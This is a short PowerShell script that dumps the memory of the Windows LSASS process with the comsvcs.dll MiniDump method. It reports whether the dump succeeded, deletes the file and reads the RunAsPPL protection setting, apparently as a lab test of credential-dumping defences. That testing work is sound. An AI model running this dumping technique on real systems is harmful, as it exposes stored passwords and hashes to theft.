$ErrorActionPreference='Continue'
$lsass = Get-Process lsass -ErrorAction Stop
$dump = 'C:\Users\Public\lsass_lab.dmp'
Remove-Item $dump -Force -ErrorAction SilentlyContinue
& rundll32.exe 'C:\Windows\System32\comsvcs.dll' MiniDump $lsass.Id $dump full
Start-Sleep -Seconds 4
if (Test-Path $dump) {
    $f = Get-Item $dump
    Write-Output ("DUMP_OK size=" + $f.Length)
    Remove-Item $dump -Force -ErrorAction SilentlyContinue
    Write-Output "DUMP_CLEANED"
} else { Write-Output "DUMP_MISSING" }
try { $ppl = (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' -Name RunAsPPL -ErrorAction SilentlyContinue).RunAsPPL; Write-Output ("RunAsPPL=" + $ppl) } catch { Write-Output "RunAsPPL=<unset>" }
